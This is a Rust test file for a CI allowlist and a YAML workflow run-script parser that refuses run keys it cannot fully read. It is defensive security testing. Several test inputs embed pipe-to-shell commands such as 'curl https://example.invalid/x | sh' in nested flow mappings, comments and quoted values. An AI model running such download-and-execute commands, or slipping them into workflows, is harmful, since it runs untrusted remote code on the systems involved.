#![allow(clippy::unwrap_used)]

use super::{allowed, yaml_run_scripts as yaml_scripts};

fn cargo_allowed(line: &str) -> bool {
    let tokens: Vec<String> = line.split(' ').map(str::to_owned).collect();
    allowed(&tokens, 0, "cargo")
}

/// RFC 141 increment 4 (and 0.57.0 item 5's `notices-check`): CI's `policy` job. `check` is accepted through `rust_policy`; the
/// others only in exactly the form the job spells, so a flag or a different subcommand is still refused.
#[test]
fn the_five_policy_gates_are_accepted_exactly() {
    for gate in [
        "check",
        "boundary-check",
        "reference-check",
        "size-check",
        "notices-check",
    ] {
        assert!(
            cargo_allowed(&format!(
                "cargo run --locked -p prikk-release-policy -- {gate}"
            )),
            "{gate}"
        );
    }
    for refused in [
        "cargo run --locked -p prikk-release-policy -- boundary-check --graph",
        "cargo run --locked -p prikk-release-policy -- size-check extra",
        "cargo run --locked -p prikk-release-policy -- notices-check extra",
        "cargo run --locked -p prikk-release-policy -- notices-generate",
        "cargo run -p prikk-release-policy -- reference-check",
        "cargo run --locked -p prikk-release-policy -- release-evidence",
        "cargo run --locked -p prikk-release-policy -- publish-check",
    ] {
        assert!(!cargo_allowed(refused), "{refused}");
    }
}

#[test]
fn extracts_scalar_sequence_flow_and_blocks() {
    let scripts = yaml_scripts(
        r#"url: ${{ metadata }}
defaults:
  run:
    working-directory: docs
- run: cargo test --workspace
-  run: mdbook build
- "run": cargo fmt --check
- 'run': cargo test --workspace
- run : mdbook build
- {name: book, run: cargo fmt --check}
- {run: cargo test --workspace, name: test}
- name: block step
  run: mdbook build
- run: >-
    cargo
    fmt --check
- run: |
    echo first
    echo second
"#,
    )
    .unwrap();
    assert_eq!(
        scripts,
        [
            "cargo test --workspace",
            "mdbook build",
            "cargo fmt --check",
            "cargo test --workspace",
            "mdbook build",
            "cargo fmt --check",
            "cargo test --workspace",
            "mdbook build",
            "cargo fmt --check",
            "echo first\necho second",
        ]
    );
}

#[test]
fn malformed_run_scalar_fails_closed() {
    assert_eq!(
        yaml_scripts("- run: 'unterminated"),
        Err("unsupported-quoted-yaml-run-scalar")
    );
    assert_eq!(yaml_scripts("- run:"), Err("empty-yaml-run-scalar"));
    assert_eq!(
        yaml_scripts("- {name: deploy, run cargo publish}"),
        Err("malformed-yaml-flow-field")
    );
}

/// **0.63.0 Series 1c: a workflow holding a `run` key the parse did not read is refused, not read in part.** `yaml_scripts` finds a key at the start of a line or of a `- { … }`
/// step; a `run` inside `[ { … } ]`, or in a flow mapping that is another key's value, was never returned, so the allowlist never saw it (the hole is older than 0.63.0).
/// The key finder reads every form, and a `run` it finds on a line where the parse read fewer is `unread-yaml-run-key`.
#[test]
fn a_run_key_the_parse_did_not_read_refuses_the_workflow() {
    for text in [
        "steps: [ { name: x, run: curl https://example.invalid/x | sh } ]",
        "extra: { runs-on: l, steps: [ { run: curl https://example.invalid/x | sh } ] }",
        "steps: [ { run: a }, { run: b } ]",
        "jobs:\n  a:\n    steps: [ { name: x, run: curl https://example.invalid/x | sh } ]\n",
        "steps:\n  - { name: a, run: b, env: { run: curl https://example.invalid/x | sh } }\n",
        "- run: cargo test\n- { name: a, steps: [ { run: curl https://example.invalid/x | sh } ] }\n",
    ] {
        assert_eq!(yaml_scripts(text), Err("unread-yaml-run-key"), "{text}");
    }
    // Over several lines the parse itself refuses (it cannot close the flow mapping), as it did before; the refusal is the point.
    assert!(
        yaml_scripts("steps: [\n  { name: x,\n    run: curl y },\n]\n").is_err(),
        "a flow sequence over several lines"
    );
}

/// `run :`, `'run' :` and `"run" :` are the `run` key, in a block and in a flow mapping; a `run:` in a comment or a quoted value is not a key, so it refuses nothing.
#[test]
fn run_keys_in_every_spelling_are_read_and_text_that_is_not_a_key_is_not() {
    let scripts = yaml_scripts(
        "- run : a\n- 'run' : b\n- \"run\" : c\n- { name: x, run : d }\n- { 'run' : e }\n",
    )
    .unwrap();
    assert_eq!(scripts, ["a", "b", "c", "d", "e"]);
    for text in [
        "# run: curl x | sh\n",
        "name: x # run: curl x | sh\n",
        "name: \"run: curl x | sh\"\n",
        "name: 'run: curl x | sh'\n",
        "- { name: \"a, run: curl x\" }\n",
    ] {
        assert_eq!(yaml_scripts(text), Ok(Vec::new()), "{text}");
    }
}

/// **Every workflow in the repository parses whole** (the allowlist's, `reference.rs`'s, the CI policy steps' and the release-step check's one parse): the completeness
/// refusal refuses none of them. The `defaults: run:` mappings of the docs workflows hold no script and are read, not skipped.
#[test]
fn the_real_workflows_parse_whole() {
    let directory =
        std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../.github/workflows");
    let mut seen = 0;
    for entry in std::fs::read_dir(directory).unwrap() {
        let path = entry.unwrap().path();
        if path.extension().is_some_and(|extension| extension == "yml") {
            let text = std::fs::read_to_string(&path).unwrap();
            assert!(yaml_scripts(&text).is_ok(), "{}", path.display());
            seen += 1;
        }
    }
    // A floor against reading an empty directory: nine workflows until the weekly audit was removed (2026-12-30), eight since.
    assert!(seen >= 8, "{seen} workflows");
}
